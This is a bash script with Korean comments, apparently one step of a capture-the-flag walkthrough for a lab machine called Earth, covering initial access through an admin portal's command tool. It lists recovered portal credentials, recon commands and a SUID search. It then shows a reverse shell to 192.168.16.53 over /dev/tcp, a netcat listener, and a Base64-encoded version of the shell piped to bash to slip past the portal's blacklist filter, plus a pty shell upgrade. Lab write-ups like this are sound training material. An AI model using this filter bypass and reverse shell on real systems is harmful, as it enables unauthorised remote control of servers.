#!/usr/bin/env bash
# ============================================================
# 04_initial_access.sh  —  초기 침투 (관리자 포털 RCE → 리버스 셸)
# ============================================================
# 관리자 포털 로그인:  https://earth.local/admin/
#   ID : terra
#   PW : earthclimatechangebad4humans   (XOR 복호화로 복구)
# "Admin Command Tool" 에서 아래 명령을 실행 (= 원격 명령 실행 / RCE)
# ------------------------------------------------------------

# [1] 실행 권한 확인
whoami
#  = apache
id
#  = uid=48(apache) gid=48(apache) groups=48(apache)

# [2] 쓰기 가능한 디렉터리 확인 (others 쓰기 w 가 있는 곳)
ls -la /
#  → /tmp 만 drwxrwxrwt  (apache 가 파일 생성 가능)

# [3] user flag 위치 정찰
ls -la /home
#  → drwx------ earth earth  (apache 로는 접근 불가, 권한 상승 필요)

# [4] SUID 바이너리 탐색 (권한 상승 경로 찾기)
find / -perm -4000 -type f 2>/dev/null
#  → ... /usr/bin/reset_root  (시스템 기본이 아닌 커스텀 바이너리, 의심)

# ------------------------------------------------------------
# [5] 리버스 셸 — 입력 필터 우회 (Base64)
# ------------------------------------------------------------
# (5-1) 날것 리버스 셸은 차단됨:
#   CLI> bash -c 'bash -i >& /dev/tcp/192.168.16.53/4444 0>&1'
#        → "Remote connections are forbidden."
#   = /dev/tcp 등 위험 문자열을 검사하는 블랙리스트 필터

# (5-2) 칼리에서 리스너 대기
#   sudo nc -lvnp 5555

# (5-3) 리버스 셸 명령을 Base64로 인코딩 (필터 눈속임)
#   원본 : bash -i >& /dev/tcp/192.168.16.53/5555 0>&1
#   b64  : YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjE2LjUzLzU1NTUgMD4mMQ==

# (5-4) 관리자 명령창에 입력 → 서버 내부에서 디코딩되어 실행 (필터 통과)
echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjE2LjUzLzU1NTUgMD4mMQ== | base64 -d | bash
#  → 칼리 리스너에 연결:  connect to [192.168.16.53] from [192.168.16.90]
#  → bash-5.1$  (apache 권한 셸 획득)

# (5-5) 셸 안정화 (대화형 su 가능하게)
python3 -c 'import pty;pty.spawn("/bin/bash")'
